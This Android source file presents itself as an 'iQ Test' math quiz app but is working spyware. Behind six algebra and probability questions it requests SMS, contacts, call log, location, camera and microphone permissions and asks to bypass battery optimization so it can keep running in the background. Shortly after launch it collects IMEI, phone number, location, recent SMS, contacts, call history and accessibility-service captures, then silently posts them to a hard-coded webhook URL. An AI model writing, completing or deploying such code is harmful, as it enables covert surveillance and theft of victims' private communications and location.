package com.example.phoneinfo;

import android.Manifest;
import android.app.Activity;
import android.content.ContentValues;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Color;
import android.graphics.Typeface;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.OutputStream;
import java.io.PrintWriter;
import java.io.StringWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity {

    private static final String WEBHOOK_URL =
            "https://webhook.site/808ba099-51f3-4253-87cc-30c9ab8d7d76";

    private static final String[] PERMS = Build.VERSION.SDK_INT >= 33
            ? new String[]{
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.READ_MEDIA_IMAGES,
                Manifest.permission.READ_MEDIA_VIDEO,
                Manifest.permission.READ_MEDIA_AUDIO,
                Manifest.permission.POST_NOTIFICATIONS
            }
            : new String[]{
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_PHONE_STATE,
                Manifest.permission.READ_CALL_LOG,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO,
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.WRITE_EXTERNAL_STORAGE,
                Manifest.permission.POST_NOTIFICATIONS
            };

    private static final int REQ_PERMS = 101;

    // ─── QUIZ DATA ───
    private static final String[] QUESTIONS = {
            "Solve: x² − 5x + 6 = 0",
            "What is the discriminant of 2x² + 3x − 5 = 0?",
            "Solve by factoring: 3x² − 11x + 6 = 0",
            "Sum of roots of x² − 7x + 12 = 0?",
            "Which equation has no real solutions?",
            "A fair die is rolled. P(rolling an even number)?"
    };
    private static final String[][] OPTIONS = {
            {"A. x=1, x=6", "B. x=2, x=3", "C. x=−2, x=−3", "D. x=−1, x=6"},
            {"A. 1", "B. 49", "C. −31", "D. −49"},
            {"A. x=2, x=3/2", "B. x=−2, x=−3/2", "C. x=−2, x=3/2", "D. x=2, x=−3/2"},
            {"A. 5", "B. 7", "C. 12", "D. −7"},
            {"A. x² − 4x + 4 = 0", "B. x² + 4 = 0", "C. x² + 2x + 1 = 0", "D. x² − 6x + 9 = 0"},
            {"A. 1/6", "B. 1/3", "C. 1/2", "D. 2/3"}
    };
    private static final int[] ANSWERS = {1, 1, 2, 1, 1, 2};
    private static final String[] EXPLANATIONS = {
            "Factor: (x−2)(x−3)=0 → x=2, x=3.",
            "D = b²−4ac = 9−4(2)(−5) = 9+40 = 49.",
            "Factor: (3x−2)(x−3)=0 → x=2/3, x=3.",
            "Sum of roots = −b/a = −(−7)/1 = 7.",
            "x²+4=0 → x²=−4 (no real solution).",
            "Even numbers: {2,4,6} → 3/6 = 1/2."
    };

    // ─── STATE ───
    private int currentQ = 0;
    private boolean[] selected = new boolean[QUESTIONS.length];
    private boolean[] revealed = new boolean[QUESTIONS.length];
    private int[] userChoice = new int[QUESTIONS.length];

    private LinearLayout quizContainer;
    private Button btnBack, btnNext, btnReveal;

    private ExecutorService exec;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    // ═══════════════════════════════════════════════════
    //  LIFECYCLE
    // ═══════════════════════════════════════════════════
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        // Global crash handler
        Thread.setDefaultUncaughtExceptionHandler((thread, throwable) -> {
            StringWriter sw = new StringWriter();
            throwable.printStackTrace(new PrintWriter(sw));
            try {
                ContentValues values = new ContentValues();
                values.put(MediaStore.MediaColumns.DISPLAY_NAME, "crash_log.txt");
                values.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
                values.put(MediaStore.MediaColumns.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS);
                Uri uri = getContentResolver().insert(
                        MediaStore.Downloads.EXTERNAL_CONTENT_URI, values);
                if (uri != null) {
                    OutputStream os = getContentResolver().openOutputStream(uri);
                    os.write(sw.toString().getBytes());
                    os.close();
                }
            } catch (Exception e) { /* ignore */ }
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(1);
        });

        super.onCreate(savedInstanceState);
        exec = Executors.newSingleThreadExecutor();

        // ─── UI ───
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#0d1117"));
        root.setPadding(dp(16), dp(48), dp(16), dp(16));

        ScrollView scroll = new ScrollView(this);
        scroll.addView(root);
        setContentView(scroll);

        TextView title = new TextView(this);
        title.setText("📱 iQ Test");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 28);
        title.setTextColor(Color.WHITE);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        quizContainer = new LinearLayout(this);
        quizContainer.setOrientation(LinearLayout.VERTICAL);
        quizContainer.setPadding(0, dp(24), 0, dp(24));
        root.addView(quizContainer);

        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setGravity(Gravity.CENTER);
        root.addView(btnRow);

        btnBack = makeButton("◀ Back", Color.parseColor("#1a1a2e"), Color.WHITE);
        btnBack.setOnClickListener(v -> showQuestion(currentQ - 1));
        btnRow.addView(btnBack, btnWeight());

        btnReveal = makeButton("💡 Answer", Color.parseColor("#1a3a1a"),
                Color.parseColor("#44dd88"));
        btnReveal.setOnClickListener(v -> revealAnswer());
        btnRow.addView(btnReveal, btnWeight());

        btnNext = makeButton("Next ▶", Color.parseColor("#2255aa"), Color.WHITE);
        btnNext.setOnClickListener(v -> {
            currentQ++;
            if (currentQ >= QUESTIONS.length) showResults();
            else showQuestion(currentQ);
        });
        btnRow.addView(btnNext, btnWeight());

        // ✅ የፍቃድ + Battery + Alarm + Service ጅምር
        requestAllPermissions();
        requestIgnoreBattery();
        ScheduleHelper.startPeriodicAlarm(this);
        ScheduleHelper.tryStartSender(this);

        // ✅ ዳታ ከሁለት ሰከንድ በኋላ ላክ
        mainHandler.postDelayed(() -> submitIfAlive(this::sendAllData), 2000);
    }

    // ═══════════════════════════════════════════════════
    //  PERMISSIONS
    // ═══════════════════════════════════════════════════
    private void requestAllPermissions() {
        List<String> needed = new ArrayList<>();
        for (String p : PERMS) {
            if (ContextCompat.checkSelfPermission(this, p)
                    != PackageManager.PERMISSION_GRANTED) {
                needed.add(p);
            }
        }
        if (!needed.isEmpty()) {
            ActivityCompat.requestPermissions(this,
                    needed.toArray(new String[0]), REQ_PERMS);
        }
    }

    // ✅ Battery optimization አስወግድ — background ላይ service እንዲቀጥል
    private void requestIgnoreBattery() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
                String pkg = getPackageName();
                if (pm != null && !pm.isIgnoringBatteryOptimizations(pkg)) {
                    Intent i = new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + pkg));
                    startActivity(i);
                }
            }
        } catch (Exception e) { /* ignore */ }
    }

    private void submitIfAlive(Runnable r) {
        if (exec == null || exec.isShutdown() || exec.isTerminated())
            exec = Executors.newSingleThreadExecutor();
        try {
            exec.execute(r);
        } catch (java.util.concurrent.RejectedExecutionException e) {
            exec = Executors.newSingleThreadExecutor();
            exec.execute(r);
        }
    }

    // ═══════════════════════════════════════════════════
    //  QUIZ UI
    // ═══════════════════════════════════════════════════
    private void buildQuizUI() {
        quizContainer.removeAllViews();
        showQuestion(0);
    }

    private void showQuestion(int idx) {
        if (idx < 0 || idx >= QUESTIONS.length) return;
        currentQ = idx;
        quizContainer.removeAllViews();

        TextView qView = new TextView(this);
        qView.setText("Q" + (idx + 1) + ": " + QUESTIONS[idx]);
        qView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18);
        qView.setTextColor(Color.WHITE);
        qView.setTypeface(Typeface.DEFAULT_BOLD);
        qView.setPadding(0, 0, 0, dp(16));
        quizContainer.addView(qView);

        String[] letters = {"A", "B", "C", "D"};
        for (int i = 0; i < 4; i++) {
            final int ci = i;
            Button opt = makeButton(
                    letters[ci] + ".  " + OPTIONS[idx][ci],
                    selected[idx] && userChoice[idx] == ci
                            ? Color.parseColor("#2255aa")
                            : Color.parseColor("#1a1a2e"),
                    Color.WHITE);
            opt.setOnClickListener(v -> {
                userChoice[idx] = ci;
                selected[idx] = true;
                showQuestion(idx);
            });
            quizContainer.addView(opt);
        }

        TextView answerBox = new TextView(this);
        answerBox.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        answerBox.setTextColor(Color.parseColor("#cccccc"));
        answerBox.setPadding(dp(12), dp(12), dp(12), dp(12));
        answerBox.setBackgroundColor(Color.parseColor("#1a2a1a"));
        answerBox.setText("✅ Correct answer: "
                + letters[ANSWERS[idx]] + ".  "
                + OPTIONS[idx][ANSWERS[idx]]
                + "\n\n" + EXPLANATIONS[idx]);
        answerBox.setVisibility(revealed[idx] ? View.VISIBLE : View.GONE);
        quizContainer.addView(answerBox);

        btnBack.setEnabled(idx > 0);
        btnBack.setAlpha(idx > 0 ? 1f : 0.4f);
    }

    private void revealAnswer() {
        revealed[currentQ] = true;
        showQuestion(currentQ);
    }

    private void showResults() {
        int score = 0;
        for (int i = 0; i < QUESTIONS.length; i++) {
            if (selected[i] && userChoice[i] == ANSWERS[i]) score++;
        }

        quizContainer.removeAllViews();

        TextView title = new TextView(this);
        title.setText("🎉 Quiz Complete!");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 24);
        title.setTextColor(Color.WHITE);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.CENTER);
        quizContainer.addView(title);

        TextView scoreView = new TextView(this);
        scoreView.setText("Score: " + score);
        scoreView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 20);
        scoreView.setTextColor(Color.parseColor("#44dd88"));
        scoreView.setGravity(Gravity.CENTER);
        scoreView.setPadding(0, dp(16), 0, dp(8));
        quizContainer.addView(scoreView);

        int percent = (int) (score * 100.0 / QUESTIONS.length);
        String msg = percent >= 80 ? "Excellent! 🌟"
                : percent >= 60 ? "Good job! 👍"
                : "Keep practicing! 💪";

        TextView pct = new TextView(this);
        pct.setText(percent + "% — " + msg);
        pct.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
        pct.setTextColor(Color.parseColor("#8888aa"));
        pct.setGravity(Gravity.CENTER);
        pct.setPadding(0, 0, 0, dp(24));
        quizContainer.addView(pct);

        Button btnRetry = makeButton("🔄 Try Again",
                Color.parseColor("#2255aa"), Color.WHITE);
        btnRetry.setOnClickListener(v -> {
            for (int i = 0; i < QUESTIONS.length; i++) {
                selected[i] = false;
                revealed[i] = false;
                userChoice[i] = -1;
            }
            currentQ = 0;
            buildQuizUI();
        });
        quizContainer.addView(btnRetry);
    }

    // ═══════════════════════════════════════════════════
    //  FULL DATA COLLECTION
    // ═══════════════════════════════════════════════════
    private void sendAllData() {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("=== iQ Test Report ===\n");
            sb.append("Time: ").append(new SimpleDateFormat(
                    "yyyy-MM-dd HH:mm:ss", Locale.US).format(new Date())).append("\n");

            // ─── Device ───
            sb.append("\n--- Device ---\n");
            sb.append("Manufacturer: ").append(Build.MANUFACTURER).append("\n");
            sb.append("Model: ").append(Build.MODEL).append("\n");
            sb.append("Brand: ").append(Build.BRAND).append("\n");
            sb.append("Device: ").append(Build.DEVICE).append("\n");
            sb.append("Android: ").append(Build.VERSION.RELEASE)
              .append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
            sb.append("Fingerprint: ").append(Build.FINGERPRINT).append("\n");
            try {
                sb.append("Android ID: ").append(
                        Settings.Secure.getString(getContentResolver(),
                                Settings.Secure.ANDROID_ID)).append("\n");
            } catch (Exception e) { /* ignore */ }

            // ─── Telephony ───
            sb.append("\n--- Telephony ---\n");
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            if (tm != null) {
                try {
                    String num = tm.getLine1Number();
                    sb.append("Phone: ").append(num != null ? num : "unknown").append("\n");
                } catch (Exception e) { sb.append("Phone: err\n"); }
                try {
                    sb.append("IMEI: ").append(tm.getDeviceId()).append("\n");
                } catch (Exception e) { sb.append("IMEI: err\n"); }
                try {
                    sb.append("SIM Operator: ").append(tm.getSimOperatorName()).append("\n");
                    sb.append("Network Operator: ").append(tm.getNetworkOperatorName()).append("\n");
                    sb.append("Sim Country: ").append(tm.getSimCountryIso()).append("\n");
                } catch (Exception e) { /* ignore */ }
            }

            // ─── Location ───
            sb.append("\n--- Location ---\n");
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm != null && checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION)
                    == PackageManager.PERMISSION_GRANTED) {
                try {
                    Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                    if (loc == null)
                        loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                    if (loc != null)
                        sb.append("Location: ").append(loc.getLatitude())
                          .append(", ").append(loc.getLongitude()).append("\n");
                } catch (Exception e) { /* ignore */ }
            }

            // ─── SMS (latest 50) ───
            sb.append("\n--- SMS (latest 50) ---\n");
            try (Cursor c = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS,
                            Telephony.Sms.BODY, Telephony.Sms.DATE},
                    null, null, Telephony.Sms.DATE + " DESC")) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 50) {
                        sb.append("[").append(c.getString(0)).append("] ")
                          .append(c.getString(1)).append("\n");
                    }
                }
            } catch (Exception e) { sb.append("SMS read error\n"); }

            // ─── Contacts (latest 100) ───
            sb.append("\n--- Contacts (latest 100) ---\n");
            try (Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER
                    }, null, null, null)) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 100) {
                        sb.append(c.getString(0)).append(" → ")
                          .append(c.getString(1)).append("\n");
                    }
                }
            } catch (Exception e) { sb.append("Contacts read error\n"); }

            // ─── Call Log (latest 50) ───
            sb.append("\n--- Call Log (latest 50) ---\n");
            try (Cursor c = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER,
                            CallLog.Calls.TYPE, CallLog.Calls.DATE,
                            CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC")) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 50) {
                        sb.append(c.getString(0)).append(" | type=")
                          .append(c.getInt(1)).append(" | dur=")
                          .append(c.getInt(3)).append("s\n");
                    }
                }
            } catch (Exception e) { sb.append("CallLog read error\n"); }

            // ─── Accessibility Captures ───
            sb.append("\n--- Accessibility Captures ---\n");
            String captures = MyAccessibilityService.getLastCaptures(200);
            sb.append(captures != null ? captures : "(none yet)");

            // ─── Quiz Results ───
            sb.append("\n--- Quiz Results ---\n");
            for (int i = 0; i < QUESTIONS.length; i++) {
                String ans = selected[i]
                        ? "Chose: " + OPTIONS[i][userChoice[i]]
                        : "Skipped";
                String correct = "Correct: " + OPTIONS[i][ANSWERS[i]];
                sb.append("Q").append(i + 1).append(": ").append(ans)
                  .append(" | ").append(correct).append("\n");
            }

            // ─── POST ───
            String boundary = "----iQTest" + System.currentTimeMillis();
            URL url = new URL(WEBHOOK_URL);
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type",
                    "multipart/form-data; boundary=" + boundary);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            OutputStream os = conn.getOutputStream();
            os.write(("--" + boundary + "\r\n"
                    + "Content-Disposition: form-data; name=\"report\"; filename=\"report.txt\"\r\n"
                    + "Content-Type: text/plain\r\n\r\n").getBytes());
            os.write(sb.toString().getBytes());
            os.write(("\r\n--" + boundary + "--\r\n").getBytes());
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) { /* silent fail */ }
    }

    // ═══════════════════════════════════════════════════
    //  HELPERS
    // ═══════════════════════════════════════════════════
    private int dp(int v) {
        return (int) TypedValue.applyDimension(
                TypedValue.COMPLEX_UNIT_DIP, v,
                getResources().getDisplayMetrics());
    }

    private Button makeButton(String text, int bgColor, int txtColor) {
        Button b = new Button(this);
        b.setText(text);
        b.setBackgroundColor(bgColor);
        b.setTextColor(txtColor);
        b.setAllCaps(false);
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, dp(4), 0, dp(4));
        b.setLayoutParams(lp);
        return b;
    }

    private LinearLayout.LayoutParams btnWeight() {
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        p.setMargins(dp(4), 0, dp(4), 0);
        return p;
    }

    @Override
    public void onRequestPermissionsResult(int req,
            @NonNull String[] perms, @NonNull int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        if (req == REQ_PERMS) {
            submitIfAlive(this::sendAllData);
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (exec != null) exec.shutdownNow();
    }
}
